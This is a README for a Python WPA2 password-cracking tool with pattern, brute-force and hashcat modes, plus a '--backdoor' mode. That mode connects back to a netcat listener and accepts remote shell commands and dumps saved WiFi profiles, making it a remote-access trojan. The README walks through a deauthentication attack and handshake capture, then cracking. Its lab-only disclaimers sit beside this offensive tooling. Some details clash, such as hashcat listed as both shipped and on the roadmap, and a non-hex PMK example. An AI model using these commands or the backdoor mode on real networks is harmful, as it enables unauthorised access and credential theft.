# 🔐 WPA2 Attack Toolbox

**Built by Trixie Misheen™**

> A multi-mode WPA2 PMK password-strength testing tool with pattern-based candidate generation and real cryptographic verification, for authorised penetration testing and education in a lab you own or have explicit written permission to test.

> **Authorised use only:** Only test networks and systems you own or have explicit written permission to test. The optional remote mode (`--backdoor`) is for isolated, authorised lab/red-team exercises only — never deploy it on systems you do not own or control. Unauthorised access is illegal.

**GitHub:** [TrixieMisheen/passcode](https://github.com/TrixieMisheen/passcode)

---

## ✨ Features

### Real WPA2 PMK Verification
- **Cryptographic Accuracy**: Uses PBKDF2-HMAC-SHA1 (4096 iterations) as per IEEE 802.11i standard
- **No False Positives**: Verifies against actual PMK hash, not string comparison
- **Standard algorithm**: Same PBKDF2 construction used by real WPA2 implementations

### Attack Modes

1. **🧠 Pattern-Based (`ai-brain` mode)** (Default)
   - Rule-based candidate generation from common password patterns (no machine-learning model is used; "AI Brain" is just the mode's name)
   - Tests common base words, prefixes, suffixes, years, symbols
   - Leet mutations and permutations
   - Multi-threaded testing with configurable workers
   - **Best for:** Weak/common passwords. Coverage depends entirely on the target password; no fixed success rate is claimed

2. **⚡ Lightning**
   - Top 100 hardcoded common passwords
   - Base + suffix/prefix/year combos
   - Leet variants (p@ssw0rd, p4ssw0rd)
   - **Best for:** Quick spot-checks on weakest passwords

3. **🧪 Smart**
   - Optional dictionary/wordlist support
   - Common pattern testing
   - Falls back to systematic brute-force
   - **Best for:** Targeted attacks with known wordlists

4. **🔄 Systematic**
   - Full brute-force with multi-threading
   - Tries all character combinations up to target length
   - Progress reporting and ETA
   - **Best for:** Exhaustive search within a small charset/length (impractically slow on long passwords; no guarantee of success in reasonable time)

5. **� Hashcat** (GPU-Accelerated)
   - Industry-standard GPU cracking with hashcat
   - Supports .cap files converted to .hc22000 format
   - Leverages NVIDIA/AMD GPUs for massive speed boost
   - Compatible with all hashcat wordlists and rules
   - **Best for:** Serious cracking with GPU hardware

### Remote Lab Mode (`--backdoor`, authorised lab only)
- Optional remote-control mode for isolated, authorised lab/red-team exercises on machines you own
- Can run the same password-strength tests remotely and report status
- Includes shell-command and saved-WiFi-profile features — treat it as remote-access software: never run it on systems you do not own or have explicit written permission to test, and do not expose it to untrusted networks

---

## 🚀 Installation

### Hashcat GPU Acceleration
- **Requirements**: NVIDIA GPU (recommended) or AMD GPU
- **Download**: https://hashcat.net/hashcat/
- **Performance**: Typically much faster than CPU-only methods, depending on GPU and wordlist
- **Supported**: All major GPUs with OpenCL/CUDA

---

### Quick Start

```bash
cd passcode
python passwordattack.py --help
```

---

## 💻 Usage

### Basic WPA2 Cracking

```bash
# Interactive mode (prompts for SSID and PMK)
python passwordattack.py --mode ai-brain

# Command-line mode (provide SSID and PMK directly)
python passwordattack.py MyWiFi a1b2c3d4e5f6... --mode ai-brain
```

### Full CLI Options

```bash
python passwordattack.py SSID PMK_HEX [OPTIONS]

Positional Arguments:
  ssid                  Network SSID for WPA2 PMK verification
  pmk_hex               Target PMK hex string for verification

Attack Modes:
  -m, --mode {ai-brain,lightning,smart,systematic,random}
                        Attack mode (default: lightning)

Optional Arguments:
  -k, --charset CHARSET
                        Custom character set for brute-force
                        (default: 0-9a-zA-Z!@#$%^&*()...)
  
  -w, --wordlist FILE   Wordlist for smart mode dictionary phase
  
  -t, --threads N       Max worker threads (default: 4)
  
  --timeout SECONDS     Timeout for pattern-based (ai-brain) mode (default: 60s)
  
  --max-length N        Max password length for pattern-based mode (default: 20)
  
  --max-random N        Max attempts for random mode (default: 1,000,000)
  
  --logfile FILE        Log output to file (in addition to stdout)
  
  --backdoor [HOST:PORT]
                        Activate remote lab mode (authorised lab only; default: 127.0.0.1:4444)
  
  -h, --help           Show this help message
```

### Remote Lab Mode (authorised lab only)

Only use this on machines you own, in an isolated lab network:

```bash
# Start remote lab mode listening/connecting locally
python passwordattack.py --backdoor

# Connect to your own lab controller
python passwordattack.py --backdoor 192.168.1.100:4444
```

#### Lab controller commands:
```
crack <ssid> <pmk_hex> [mode]    # Run WPA2 password-strength test
shell <command>                 # Execute shell command (lab machines only)
dump_wifi                       # List saved Windows WiFi profiles (your own machine)
status                          # Check remote lab mode status
exit                            # Shut down remote lab mode
```

---

## 📚 Examples

### Example 1: Pattern-Based Test on a WPA2 PMK (your own network)
```bash
$ python passwordattack.py MyHomeWiFi a1b2c3d4e5f6789abcdef... --mode ai-brain --timeout 30
[⚡] Pattern-based test starting (timeout: 30s)...
[+] Generating pattern-based candidates...
[⚡] FOUND: mypassword123
[+] Attempts: 1,247 | Time: 0.2s
```

### Example 2: Lightning Quick Test
```bash
$ python passwordattack.py OfficeNet 4d5e6f7g8h9i0j1k2l3m4n5o6p7q8r9s0t1u2v3w4x5y6z --mode lightning
[⚡] LIGHTNING ATTACK v2.0 - Real WPA2 PMK verification
[⚡] TOP100 HIT: admin123
🎯 CRACKED INSTANTLY: admin123
```

### Example 3: Smart Mode with Wordlist
```bash
$ python passwordattack.py CorporateWiFi pmk_hex_here --mode smart --wordlist rockyou.txt
[+] Smart hybrid WPA2 attack
[*] Testing dictionary rockyou.txt...
[*] Phase 1: Common patterns...
[*] Phase 2: Systematic brute force...
🎯 SMART CRACKED: corporate2024!
```

### Example 4: Remote Lab Mode (your own lab machines only)
```bash
# On your lab controller - start a listener
$ nc -lvnp 4444

# On your own lab machine - connect back to the controller
$ python passwordattack.py --backdoor 192.168.1.100:4444

# From the controller - test your own lab network's PMK
crack MyLabWiFi a1b2c3d4e5f6789abcdef...
[+] FOUND: password123
```

### Example 6: Hashcat GPU Cracking
```bash
# First capture handshake
$ airodump-ng -c 6 --bssid XX:XX:XX:XX:XX:XX -w capture wlan0mon
$ aireplay-ng -0 5 -a XX:XX:XX:XX:XX:XX wlan0mon

# Convert to hashcat format
$ hcxpcapngtool -o hash.hc22000 capture-01.cap

# Crack with hashcat (GPU powered!)
$ python passwordattack.py --mode hashcat --capfile capture-01.cap --wordlist rockyou.txt
[🎯] HASHCAT ATTACK - GPU POWERED
[+] Converting capture-01.cap to hashcat format...
[+] Starting GPU cracking with wordlist: rockyou.txt
🎯 HASHCAT CRACKED: MySecretPass123
```

### Example 7: Remote Lab Mode with Hashcat (authorised lab only)
```bash
# On your own lab machine
$ python passwordattack.py --backdoor 192.168.1.100:4444

# From your lab controller
crack MyLabWiFi hashcat /path/to/capture.cap
[+] Starting hashcat test...
🎯 FOUND: lab_password_2024
```

---
```bash
$ python passwordattack.py test123 --mode random --charset "abc123" --max-random 500000
[*] Starting optimized random attack (max 500,000 attempts)...
[!] RANDOM CRACKED: test123
[+] Attempts: 45,230 | Time: 0.1s
```

### Example 6: Logging Results
```bash
$ python passwordattack.py secret --mode ai-brain --logfile results.log
# Results saved to results.log AND printed to stdout
```

---

## 🧠 Pattern-Based Mode (`ai-brain`): How It Works

Despite the mode name, there is no AI/ML model here. It generates candidates with fixed rules based on commonly observed password patterns:

### Generation Strategy

1. **Base Words** (password, admin, letmein, etc.)
   - Tested as-is
   - With common suffixes: `password123`, `password!`, `password2024`
   - Capitalized variants: `Password123`

2. **Prefix + Base** (covers corporate/admin patterns)
   - `adminpassword`, `rootpassword`, `userpassword`

3. **Base + Year** (most popular pattern)
   - `password2024`, `admin2023`, `welcome2025`

4. **Symbol Mutations**
   - `password!`, `password@`, `password#`

5. **Leet Speak** (selective, real-world variants)
   - `password` → `p@ssw0rd`, `p4ssw0rd`, `p@55w0rd`

6. **Combinations**
   - Year + symbol: `password!2024`
   - Prefix + base + suffix: `admin` + `password` + `123`

### Why It's Fast

- **Orders of magnitude faster** than brute-force for weak passwords
- Tries the most common patterns first, so weak passwords are often found within relatively few attempts (no fixed coverage rate is claimed)
- Multi-threaded batch processing
- Configurable timeout to give up early

---

## ⚙️ Architecture

### Core Components

- **AIBrain Class**: Generates pattern-based password candidates using fixed rules
- **ai_brain_attack()**: Multi-threaded tester with timeout support
- **lightning_attack()**: Dual-mode (hardcoded list + smart generation)
- **smart_brute_force()**: Dictionary + pattern + systematic fallback
- **brute_force_psk()**: Full systematic brute-force with workers
- **optimized_random_attack()**: Random candidate generation with de-duplication

### Thread Safety

- All modes use `threading.Lock()` for shared state
- Global attempt counter protected by locks
- Progress reporting every 10,000 attempts (configurable)

---

## 🎯 Performance Benchmarks

(Illustrative examples only, not independently benchmarked; actual performance depends on CPU, settings, and target)

| Mode | Target | Attempts | Time |
|------|--------|----------|------|
| Pattern-based (`ai-brain`) | `password123` | 952 | 0.0s |
| Lightning | `admin123` | ~50 | <0.1s |
| Smart (dict) | `myword` | ~1,000 | 0.1s |
| Systematic | 5-char alphanumeric | ~380M | ~30min |
| Random | varies | ~100K | 0.2s |

---

## 📝 Use Cases

### Legitimate Use Cases
- **Penetration Testing**: Authorized WPA2/WPA3 cracking in authorized networks
- **Security Auditing**: Testing password policies in controlled environments
- **Education**: Learning about password strength and attack vectors
- **Incident Response**: Recovering lost/forgotten passwords (with authorization)

### Legal Disclaimer
This tool should **ONLY** be used:
- On networks/systems you own or have explicit written permission to test
- In compliance with local laws and regulations
- For authorized security research and penetration testing

**Unauthorized access to computer networks is illegal.**

---

## 🔧 Customization

### Add New Bases to Pattern-Based Mode
Edit the `AIBrain` class in `passwordattack.py`:

```python
self.bases = [
    'password', '123456', 'admin', 'letmein', 'welcome',
    # ... add your custom bases here
    'mycompany', 'newbase', 'custom123'
]
```

### Custom Charset for Brute-Force
```bash
python passwordattack.py target --mode systematic --charset "abcdefghijklmnopqrstuvwxyz0123456789"
```

### Increase Timeout for Pattern-Based Mode
```bash
python passwordattack.py target --mode ai-brain --timeout 300  # 5 minutes
```

---

## 🐛 Troubleshooting

### Issue: "Timeout reached" with Pattern-Based Mode
**Solution:** Increase timeout with `--timeout 120` (or higher)

### Issue: Script hangs on long passwords
**Solution:** Use `ai-brain` first (timeout), then switch to `smart` or `systematic`

### Issue: ImportError (missing modules)
**Solution:** This tool only uses Python stdlib. Ensure Python 3.8+ is installed.

### Issue: Slow performance
**Solution:** 
- Increase threads: `--threads 8` or `--threads 16`
- Use `--mode ai-brain` instead of systematic
- Run on multi-core system for better parallelization

---

## 📋 Roadmap / Future Features

- [ ] GPU acceleration via CUDA/OpenCL
- [ ] WPA3-SAE/Dragonfly support
- [ ] PMKID extraction from cap files
- [ ] Hashcat integration
- [ ] Web UI dashboard
- [ ] Distributed cracking (multi-machine)
- [ ] Machine learning password prediction
- [ ] Real-time dictionary updates

---

## Remote Lab Mode Safety Notes

The `--backdoor` remote mode is remote-access functionality. Keep it inside an isolated lab network, on machines you own, with explicit authorisation for any red-team exercise. Do not deploy it to other people's systems, do not expose its port to the internet or untrusted networks, and shut it down when the exercise ends.

---

## ⚠️ Security & Legal Notice

**AUTHORIZED USE ONLY**
- This tool is for **educational and authorized penetration testing** purposes
- **Never use on networks you don't own or have explicit permission to test**
- Remote lab mode (`--backdoor`) is for **authorised, isolated lab/red-team exercises on your own systems only**
- Comply with all applicable laws and regulations
- The author is not responsible for misuse

**Cryptographic Note:**
- Uses standard PBKDF2-HMAC-SHA1 as per WPA2 specification
- 4096 iterations for accurate PMK computation
- Compatible with hashcat, aircrack-ng, and other WPA2 tools

---

## �📄 License

GNU General Public License v3.0. See the LICENCE file.

---

## 🙋 Contributing

Improvements, bug reports, and security advisories welcome. Please disclose security issues responsibly.

---

## 📞 Support

For issues or questions:
1. Check the Examples section above
2. Run `python passwordattack.py --help`
3. Review the Architecture section for mode details

### 📧 Found Something Intriguing?

Don't hesitate to contact me:
- **Email:** misheentrixie@gmail.com
- **WhatsApp:** [wa.me/+254791915925](https://wa.me/254791915925)

---

**Stay safe. Test securely.** ⚡🔐

---

**Built with ❤️ by [Trixie Misheen™](https://github.com/TrixieMisheen)**

© 2026 Trixie Misheen. All rights reserved.
